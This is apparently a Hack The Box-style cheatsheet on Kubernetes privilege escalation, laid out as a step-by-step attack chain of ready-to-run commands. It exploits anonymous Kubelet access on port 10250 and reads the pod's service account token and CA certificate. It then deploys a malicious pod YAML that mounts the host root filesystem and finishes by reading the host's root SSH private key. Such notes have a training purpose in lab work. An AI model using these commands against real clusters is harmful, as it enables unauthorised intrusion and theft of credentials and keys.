
***

`
# Kubernetes Privilege Escalation (K8s)
**Tags:** #privilege-escalation #linux #containers #kubernetes #hack-the-box #cheatsheet
**Related:** [[Docker Privilege Escalation]], [[LXC LXD Privilege Escalation]]

> [!info] The Core Concept
> If Docker is a single "Meeting Room", **Kubernetes** is the automated management system for the entire building. 
> K8s manages containers (called **Pods**) across multiple servers (called **Nodes**). The attack usually relies on finding a misconfigured local manager (the **Kubelet**) that doesn't require an ID badge (**anonymous access**) to give out orders.

---

## 🏗️ K8s Architecture Basics
*   **Control Plane (Master Node):** The brains. Includes the API Server (port 6443), etcd, Scheduler, etc.
*   **Minions (Worker Nodes):** The muscle. Where the applications (Pods) actually run.
*   **Kubelet API:** The agent running on every Worker Node. Usually runs on **port 10250**. This is our primary target for initial exploitation.
*   **Service Account Token:** An automatic "visitor badge" given to every pod so it can talk to the API server. Located at `/var/run/secrets/kubernetes.io/serviceaccount/`.

---

## ⛓️ The K8s Privilege Escalation Chain

### Step 1: Discover Anonymous Kubelet Access
Check if the Kubelet API on the target node allows unauthenticated (anonymous) access.
```bash
# Basic curl test
curl -k https://<NODE_IP>:10250/pods

# Using kubeletctl for a cleaner list
kubeletctl -i --server <NODE_IP> pods
```

### Step 2: Break into a Pod (RCE)
Find a running pod (e.g., `nginx`) and execute a command inside it to see your privileges.
```bash
# Check if the pod is vulnerable to RCE
kubeletctl -i --server <NODE_IP> scan rce

# Execute 'id' inside the pod to check privileges
kubeletctl -i --server <NODE_IP> exec "id" -p <pod_name> -c <container_name>
```
*Target output: `uid=0(root)`*

### Step 3: Steal the Service Account Token & Cert
Because you are root inside the pod, you can steal the pod's "visitor badge" (Token and CA Certificate) to talk to the main API Server.
```bash
# Steal the Token
kubeletctl -i --server <NODE_IP> exec "cat /var/run/secrets/kubernetes.io/serviceaccount/token" -p <pod_name> -c <container_name> | tee k8.token

# Steal the Certificate
kubeletctl --server <NODE_IP> exec "cat /var/run/secrets/kubernetes.io/serviceaccount/ca.crt" -p <pod_name> -c <container_name> | tee ca.crt
```

### Step 4: Check Token Permissions
Use the stolen token to ask the main API Server what permissions this badge has. We are looking for the ability to `create pods`.
```bash
export token=$(cat k8.token)

kubectl --token=$token --certificate-authority=ca.crt --server=https://<API_SERVER_IP>:6443 auth can-i --list
```

### Step 5: The Malicious YAML (HostPath Mount)
If you can `create pods`, write a YAML file to deploy a new pod. The trick is to mount the **entire host filesystem (`/`)** into the pod.

**`privesc.yaml`**
```yaml
apiVersion: v1
kind: Pod
metadata:
  name: privesc
  namespace: default
spec:
  containers:
  - name: privesc
    image: nginx:1.14.2
    volumeMounts:
    - mountPath: /root
      name: mount-root-into-mnt
  volumes:
  - name: mount-root-into-mnt
    hostPath:
       path: /  # <--- THE TRICK: Mounts the host's / directory!
  automountServiceAccountToken: true
  hostNetwork: true
```

### Step 6: Deploy and Loot the Host
Apply the YAML using the stolen token, wait for the pod to start, and read the host's files from inside your new pod.
```bash
# 1. Create the malicious pod
kubectl --token=$token --certificate-authority=ca.crt --server=https://<API_SERVER_IP>:6443 apply -f privesc.yaml

# 2. Verify it is running
kubectl --token=$token --certificate-authority=ca.crt --server=https://<API_SERVER_IP>:6443 get pods

# 3. Loot the host's root SSH key (since /root in the pod = / on the host)
kubeletctl --server <NODE_IP> exec "cat /root/root/.ssh/id_rsa" -p privesc -c privesc
```
*Save the SSH key to your attacking machine and SSH directly into the host as root!*

---

## 💡 HTB Pro-Tips

> [!warning] Common Pitfalls
> - **Wrong IP for API Server:** The Node IP (where the Kubelet is) and the API Server IP are often different. Check the K8s services or network config to find the Master/API IP (usually port `6443`).
> - **Image Pull Errors:** If your malicious YAML fails to start because it can't download the `nginx` image, change the `image:` field in your YAML to an image that is *already* present on the node.
> - **Namespace matters:** Ensure you are deploying the pod in a namespace you have access to (usually `default`). Add `namespace: default` to your YAML metadata if needed.

### Quick Tool Check
- **`kubeletctl`**: A specialized tool for exploiting the Kubelet API (Node level).
- **`kubectl`**: The official CLI for interacting with the K8s API Server (Cluster level).
```